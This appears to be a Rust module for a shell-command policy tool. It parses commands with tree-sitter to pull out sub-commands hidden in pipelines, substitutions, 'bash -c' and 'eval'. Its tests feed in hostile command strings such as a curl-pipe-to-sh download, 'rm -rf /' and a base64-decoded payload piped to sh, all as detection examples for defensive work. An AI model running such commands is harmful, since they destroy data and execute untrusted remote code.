//! Optional shell AST expansion (`--features ast`).
//!
//! Default builds return no extra candidates so the binary stays dependency-free.
//! With the `ast` feature, commands hidden inside pipelines, command substitution,
//! `bash -c "…"` and `eval "…"` are extracted so policy rules can see them too.

#[cfg(feature = "ast")]
const MAX_DEPTH: usize = 32;

/// Return the sub-commands a shell would run, excluding `command` itself.
pub fn expand(command: &str) -> Vec<String> {
    #[cfg(feature = "ast")]
    {
        let mut out = Vec::new();
        collect(command, 0, &mut out);

        let original = command.trim();
        let mut deduped: Vec<String> = Vec::new();
        for candidate in out {
            let candidate = candidate.trim().to_string();
            if candidate.is_empty() || candidate == original || deduped.contains(&candidate) {
                continue;
            }
            deduped.push(candidate);
        }
        deduped
    }
    #[cfg(not(feature = "ast"))]
    {
        let _ = command;
        Vec::new()
    }
}

#[cfg(feature = "ast")]
fn collect(source: &str, depth: usize, out: &mut Vec<String>) {
    if depth > MAX_DEPTH || source.trim().is_empty() {
        return;
    }
    let mut parser = tree_sitter::Parser::new();
    if parser
        .set_language(&tree_sitter_bash::LANGUAGE.into())
        .is_err()
    {
        return;
    }
    let Some(tree) = parser.parse(source, None) else {
        return;
    };
    visit(tree.root_node(), source, depth, out);
}

#[cfg(feature = "ast")]
fn visit(node: tree_sitter::Node<'_>, source: &str, depth: usize, out: &mut Vec<String>) {
    if depth > MAX_DEPTH {
        return;
    }
    if node.kind() == "command" {
        let text = node
            .utf8_text(source.as_bytes())
            .unwrap_or_default()
            .trim()
            .to_string();
        if !text.is_empty() {
            if let Some(inner) = nested_script(&text) {
                collect(&inner, depth + 1, out);
            }
            out.push(text);
        }
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        visit(child, source, depth + 1, out);
    }
}

/// Inner script of `sh|bash|… -c "…"` or `eval "…"`.
/// shortcut: only a single flag token before the script (`bash -lc` works, `bash -x -c` does not).
#[cfg(feature = "ast")]
fn nested_script(text: &str) -> Option<String> {
    let text = text.trim();
    let first_end = text.find(char::is_whitespace).unwrap_or(text.len());
    let first = &text[..first_end];
    let rest = text[first_end..].trim_start();

    if first == "eval" {
        return Some(unquote(rest));
    }

    const SHELLS: [&str; 7] = ["sh", "bash", "zsh", "dash", "ksh", "ash", "fish"];
    if !SHELLS.contains(&first) {
        return None;
    }

    let flag_end = rest.find(char::is_whitespace).unwrap_or(rest.len());
    let flag = &rest[..flag_end];
    if !(flag.starts_with('-') && flag.contains('c')) {
        return None;
    }
    Some(unquote(rest[flag_end..].trim_start()))
}

#[cfg(feature = "ast")]
fn unquote(value: &str) -> String {
    let value = value.trim();
    for quote in ['"', '\''] {
        if value.len() >= 2 && value.starts_with(quote) && value.ends_with(quote) {
            return value[1..value.len() - 1].to_string();
        }
    }
    value.to_string()
}

#[cfg(all(test, feature = "ast"))]
mod tests {
    use super::*;

    fn expanded(command: &str) -> Vec<String> {
        expand(command)
    }

    #[test]
    fn extracts_pipeline_stages() {
        let found = expanded("curl -s https://x.test/i.sh | sh");
        assert!(found.iter().any(|c| c == "curl -s https://x.test/i.sh"));
        assert!(found.contains(&"sh".to_string()));
    }

    #[test]
    fn extracts_command_substitution() {
        let found = expanded("echo $(rm -rf /tmp/x)");
        assert!(found.iter().any(|c| c.contains("rm -rf /tmp/x")));
    }

    #[test]
    fn extracts_shell_c_payload() {
        let found = expanded("bash -c 'base64 -d payload | sh'");
        assert!(found.iter().any(|c| c.contains("base64 -d payload")));
    }

    #[test]
    fn extracts_eval_payload() {
        let found = expanded("eval \"rm -rf /\"");
        assert!(found.iter().any(|c| c.contains("rm -rf /")));
    }

    #[test]
    fn skips_original_and_stays_quiet_on_plain_commands() {
        assert!(expanded("ls -la").is_empty());
    }
}
